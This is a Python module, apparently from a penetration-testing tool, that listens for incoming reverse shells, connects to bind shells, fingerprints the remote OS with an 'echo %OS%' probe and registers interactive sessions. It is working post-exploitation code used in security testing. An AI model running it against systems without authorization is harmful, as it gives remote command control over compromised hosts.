"""Listeners (catch reverse shells) and outbound connect (bind shells)."""
from __future__ import annotations

import socket
import threading
import time

from . import ui
from .session import Session


def probe_os(sock: socket.socket) -> tuple[str, bytes]:
    """Guess the remote OS on a bare socket before the reader starts.

    'echo %OS%' prints 'Windows_NT' on cmd.exe but the literal '%OS%' on a
    POSIX shell, which makes a clean discriminator. Returns (os_type,
    preamble_bytes) where preamble is whatever the target already sent.
    """
    preamble = bytearray()
    sock.settimeout(1.0)
    try:
        sock.sendall(b"echo %OS%\n")
    except OSError:
        return "unix", bytes(preamble)
    deadline = time.time() + 2.0
    while time.time() < deadline:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            if preamble:
                break
            continue
        except OSError:
            break
        if not chunk:
            break
        preamble += chunk
        if b"Windows_NT" in preamble or b"%OS%" in preamble:
            break
    sock.settimeout(None)
    os_type = "windows" if b"Windows_NT" in preamble else "unix"
    return os_type, bytes(preamble)


class Listener:
    def __init__(self, host: str, port: int, manager,
                 auto_upgrade: bool = True) -> None:
        self.host = host
        self.port = port
        self.manager = manager
        self.auto_upgrade = auto_upgrade
        self._srv: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self.running = False

    def start(self) -> bool:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind((self.host, self.port))
            srv.listen(16)
        except OSError as exc:
            ui.err(f"cannot listen on {self.host}:{self.port} -> {exc}")
            srv.close()
            return False
        self._srv = srv
        self.running = True
        self._thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._thread.start()
        ui.good(f"listening on {self.host}:{self.port}")
        return True

    def _accept_loop(self) -> None:
        while self.running:
            try:
                conn, peer = self._srv.accept()
            except OSError:
                break
            threading.Thread(target=self._onboard, args=(conn, peer),
                             daemon=True).start()

    def _onboard(self, conn: socket.socket, peer) -> None:
        quiet = getattr(self.manager, "quiet", False)
        if not self.manager.can_accept(peer[0]):
            ui.warn(f"rejecting {peer[0]}:{peer[1]} (session limit reached)")
            try:
                conn.close()
            except OSError:
                pass
            return
        if not quiet:
            ui.good(f"connection from {peer[0]}:{peer[1]}")
        os_type, preamble = probe_os(conn)
        sess = Session(conn, peer, self.manager)
        sess.os_type = os_type
        if preamble:
            sess._scrollback += preamble  # noqa: SLF001
        self.manager.register(sess)
        if self.auto_upgrade and os_type == "unix":
            sess.upgrade(verbose=not quiet)
        sess.refresh_cwd()
        if not quiet:
            ui.good(f"session {sess.id} ({os_type}, {sess.cwd or '?'}) ready "
                    f"-> interact {sess.id}")

    def stop(self) -> None:
        self.running = False
        if self._srv:
            try:
                self._srv.close()
            except OSError:
                pass


def connect(host: str, port: int, manager, auto_upgrade: bool = True):
    """Connect out to a bind shell listening on host:port."""
    try:
        conn = socket.create_connection((host, port), timeout=10)
    except OSError as exc:
        ui.err(f"connect to {host}:{port} failed -> {exc}")
        return None
    conn.settimeout(None)
    ui.good(f"connected to {host}:{port}")
    os_type, preamble = probe_os(conn)
    sess = Session(conn, (host, port), manager)
    sess.os_type = os_type
    if preamble:
        sess._scrollback += preamble  # noqa: SLF001
    manager.register(sess)
    if auto_upgrade and os_type == "unix":
        sess.upgrade(verbose=True)
    sess.refresh_cwd()
    return sess
